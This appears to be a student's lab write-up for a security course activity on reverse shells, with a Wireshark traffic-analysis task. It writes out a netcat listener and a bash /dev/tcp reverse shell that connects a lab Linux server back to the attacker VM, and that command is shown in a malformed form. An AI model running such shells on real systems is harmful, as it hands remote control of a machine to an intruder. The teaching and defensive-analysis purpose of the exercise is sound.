# Class Activity 8.2 - Reverse Shells

A reverse shell occurs when we convince the target to connect to the attacker.  This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules.  Even so, Windows 10 will present us with a problem.

In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali.  The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on.  Some exercises will leverage our previously exploited system

## Bash Reverse Shell on Linux

1. Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials.

`ssh ina.fricke@cyber.local@10.0.17.200`

<img width="681" height="189" alt="image" src="https://github.com/user-attachments/assets/cc750e39-849b-4d16-bca1-707e1358ebd5" />

2. Determine your ip address for your kali vm's eth0

`ip addr`

10.0.17.106/24

3. On Kali, Create a nc listener on 4449/tcp

`nc -lvp 4449/tcp`

4. On Rocky Use a native bash reverse shell to connect back to your listener

`/bin/bash -i >&  echo >/dev/tcp/10.0.17.106/4449 0>&1`

What is the zero directing to?

0>&1 means: "Redirect stdin (0) to wherever stdout (1) is going"

What is -i? 

The -i flag stands for interactive mode. It tells bash to run as an interactive shell, which means:It processes commands from the input stream, It reads .bashrc and other interactive configuration files, It provides a prompt-like environment

5. Interact with sec335-rocky over your kali nc session.

<img width="497" height="93" alt="image" src="https://github.com/user-attachments/assets/a363499f-5a5c-442a-b57d-ba23f6a051aa" />

### Traffic Analysis of bash reverse shell



***

Deliverable 1. Run wireshark, create a capture filter on 4449/tcp and capture a command or two entered through the nc session. Provide a screenshot showing the followed tcp stream, similar to the screenshot below.
